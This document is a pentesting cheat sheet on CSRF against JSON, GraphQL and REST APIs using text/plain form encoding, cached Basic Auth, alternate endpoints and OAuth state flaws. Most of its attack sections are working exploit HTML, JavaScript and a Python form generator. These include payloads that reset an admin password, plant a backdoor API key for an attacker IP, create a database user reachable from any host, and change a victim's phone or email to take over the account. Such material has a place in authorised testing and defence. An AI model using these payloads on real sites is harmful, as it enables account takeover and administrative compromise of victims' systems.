# JSON CSRF and Content-Type Bypass Techniques

## Indicators

- Endpoint accepts `Content-Type: text/plain` → 200 OK
- No CSRF token in body or custom header (`X-CSRF-Token`, `X-XSRF-Token`, `X-Requested-With`)
- Cookie-based session (no enforced Bearer/Authorization at application layer)
- `SameSite` absent, `None`, or `Lax` without additional controls
- `Origin`/`Referer` not validated on state-changing requests
- GraphQL mutations succeed without custom header
- REST returns 200 when Authorization omitted but cached Basic Auth applies
- CORS wildcard on API accepting form-submittable content types
- Endpoint accepts extra/unknown JSON keys (required for dummy-field trick)

---

## Variant 1: JSON via `enctype="text/plain"` with Dummy Key

HTML forms support three `enctype` values:

| `enctype` | Body format | CORS preflight? |
|---|---|---|
| `application/x-www-form-urlencoded` | `key=value&key2=value2` | No |
| `multipart/form-data` | MIME parts | No |
| `text/plain` | Raw `name=value` | No |

Browser constructs body as `<name>=<value>` — literal `=` between field's `name` and `value`. Place JSON prefix in `name`, suffix in `value`; `=` lands in dummy field server ignores.

**Body construction:**
```
name:  {"key":"real_value","ignore_me":"
value: test"}

Sent: {"key":"real_value","ignore_me":"=test"}
```

**Conditions required:**
1. No CSRF token in body or required custom header
2. Server accepts `Content-Type: text/plain` for JSON endpoint
3. JSON body tolerates extra key
4. Cookie-based session
5. No `SameSite=Strict`

### Confirm

```http
POST /api/v1/settings HTTP/1.1
Content-Type: text/plain
Cookie: session=<victim_session>

{"key":"value","ignore_me":"test"}
```

200 OK → vulnerable.

### Exploit Form

```html
<html>
  <body>
    <form id="csrf_form"
          action="https://target.example.com/api/v1/settings"
          method="POST"
          enctype="text/plain">
      <input name='{"key":"attacker_value","ignore_me":"'
             value='test"}'>
    </form>
    <script>
      window.onload = function() { document.getElementById("csrf_form").submit(); }
    </script>
  </body>
</html>
```

### Python Generator

```python
import json, sys

def make_csrf_form(action_url, payload_dict, dummy_key="ignore_me"):
    inner = json.dumps(payload_dict)[1:-1]
    name_attr = '{' + inner + ',"' + dummy_key + '":"'
    value_attr = 'test"}'
    print(f'''<form id="csrf" action="{action_url}" method="POST" enctype="text/plain">
  <input name=\'{name_attr}\' value=\'{value_attr}\'>
</form>
<script>document.getElementById("csrf").submit();</script>''')

make_csrf_form(
    "https://target.example.com/api/v1/settings",
    {"email": "attacker@evil.com"}
)
# Sends: {"email":"attacker@evil.com","ignore_me":"=test"}
```

**SameSite notes:**
- `Strict` — blocks; attack fails.
- `Lax` (explicit) — blocks POST from cross-site; attack fails.
- Chrome default Lax — 2-minute Lax+POST exception; new sessions may be exploitable.
- `None` or absent — attack succeeds.

---

## Variant 2: GraphQL Mutations via `text/plain` Form

**Format A — Trailing `=` absorbed (array-wrapped):**
```
name:  [{"operationName":"Mutation","variables":{...},"query":"..."}]
value: (empty)
Sent:  [{"operationName":"Mutation","variables":{...},"query":"..."}]=
```
Most GraphQL servers ignore trailing `=` on array-wrapped requests.

**Format B — Dummy key absorbs `=`:**
```
name:  {"query":"mutation { ... }","ignore_me":"
value: test"}
Sent:  {"query":"mutation { ... }","ignore_me":"=test"}
```

### Checklist (Caido Replay)

```
[ ] Remove Referer header → 200 OK
[ ] Set Origin: null → 200 OK
[ ] Content-Type: text/plain → 200 OK
[ ] Remove X-CSRF-Token / X-XSRF-Token / X-Requested-With → 200 OK
→ All four pass = CSRF-vulnerable via text/plain
```

### Format A Exploit

```html
<html>
<body>
<form action="https://api.target.example.com/graphql" method="POST" enctype="text/plain">
  <input type="hidden"
         name='[{"operationName":"AddProductMutation","variables":{"input":{"product_name":"Injected","product_price":100}},"query":"mutation AddProductMutation($input: AddProductInputType) { addProduct(input: $input) { header { messages } } }"}]'
         value="" />
  <input type="submit" value="Click Me!" />
</form>
<script>document.forms[0].submit();</script>
</body>
</html>
```

**High-value mutations:**
```graphql
mutation UpdateProfile($input: ProfileInput) { updateProfile(input: $input) { id } }
mutation ChangeEmail($email: String!) { changeEmail(email: $email) { success } }
mutation DeleteItem($id: ID!) { deleteItem(id: $id) { success } }
mutation Transfer($amount: Float!, $to: String!) { transfer(amount: $amount, to: $to) { transactionId } }
```

**Common GraphQL paths:** `/graphql`, `/api/graphql`, `/v1/graphql`, `/query`, `/gql`

---

## Variant 3: REST API CSRF via Cached Basic Auth

Browser auto-attaches `Authorization` header to HTML form POST when Basic Auth credentials cached — same as page navigations. Write-only attack (CORS blocks reads) sufficient for password reset, user creation, role escalation, backdoor.

```html
<form action="https://admin.target.example.com:8443/api/v2/cli/admin/call"
      method="POST"
      enctype="text/plain">
  <input type="hidden"
         name='{"params":["--set-admin-password","-passwd","'
         value='NewPass123!@#"]}' />
</form>
```

Sent: `{"params":["--set-admin-password","-passwd","=NewPass123!@#"]}` — `=` prefix accepted in password string.

**Additional chains:**
```html
<!-- Backdoor API key -->
<form action="https://admin.target.example.com:8443/api/v2/auth/keys" method="POST" enctype="text/plain">
  <input type="hidden" name='{"ips":["<ATTACKER_IP>"],"login":"admin","description":"' value='backdoor"}' />
</form>

<!-- DB user from any host -->
<form action="https://admin.target.example.com:8443/api/v2/dbservers/1/databases/1/users" method="POST" enctype="text/plain">
  <input type="hidden" name='{"login":"attacker_db","passwd":"P@ss1","hosts":["' value='%"]}' />
</form>
```

---

## Variant 4: CSRF to ATO via Phone Number Change

CSRF changes phone/email → attacker triggers password reset → OTP to attacker → full ATO.

```html
<form method="POST"
      action="https://account.target.example.com/change-phone.json"
      enctype="text/plain">
  <input name='{"phone":"attacker-number", "ignore":"' value='"}'>
</form>
<script>document.forms[0].submit();</script>
```

Sent: `{"phone":"attacker-number", "ignore":"="}`

```
Victim visits evil page → cross-origin POST changes phone
→ Attacker triggers password reset → OTP to attacker's phone
→ Attacker sets new password → full ATO
```

---

## Variant 5: Alternate-Endpoint CSRF Bypass (Shared Session)

Primary endpoint has CSRF token → sibling endpoint shares session state but lacks protection. Common patterns:
- Different feature team / API version / mobile endpoint sharing session
- Request-forwarding endpoint injecting auth headers = universal bypass vector

**Testing methodology:**
1. Map all endpoints touching same data resource
2. Check older API versions (v1 vs v2)
3. Check mobile paths sharing web session
4. Look for `url`, `redirect`, `target`, `endpoint` params that forward with auth headers
5. Search JS bundles: `grep -r "job_id\|download\|export" <js_bundle_dir>`

---

## Variant 6: OAuth State Not Session-Bound

State generated for attacker browser → send targeted auth URL to victim → victim authorizes → state accepted globally → victim identity linked to attacker account.

**Detect:** Start OAuth in browser A, extract state, complete in browser B (incognito). Completes → not session-bound.

**Chain with login CSRF:**
1. CSRF: force victim to log into attacker's account
2. CSRF: trigger OAuth email confirmation under attacker's session
3. Victim's external identity confirmed on attacker's account → attacker logs in as victim via OAuth

---

## Variant 7: CSRF Token Leaked via Separate Endpoint

- Protected: `POST /api/v1/account/edit` requires `csrf_token`
- Leaking: `GET /api/v1/account/info` returns `csrf_token` with permissive CORS

```javascript
fetch("https://target.example.com/api/v1/account/info", { credentials: "include" })
.then(r => r.json())
.then(data => {
  return fetch("https://target.example.com/api/v1/account/edit", {
    method: "POST",
    credentials: "include",
    headers: { "Content-Type": "application/json", "X-CSRF-Token": data.csrf_token },
    body: JSON.stringify({email: "attacker@evil.example.com"})
  });
});
```

---

## Key Takeaways

- `enctype="text/plain"` bypasses assumption that JSON APIs are CSRF-safe — server accepting `text/plain` as equivalent to `application/json` is vulnerable.
- Dummy key `"ignore_me":"=value"` universally absorbs browser-inserted `=` separator; server must tolerate unknown JSON keys.
- Cached Basic Auth credentials auto-attached to HTML form POSTs — write-only CSRF against REST APIs without cookie sessions.
- GraphQL mutations cookie-authenticated without per-request tokens = direct vulnerability.
- CSRF protection must be consistent across all session-sharing endpoints — alternate paths, old API versions, mobile endpoints, forwarding endpoints all bypass when only primary endpoints hardened.
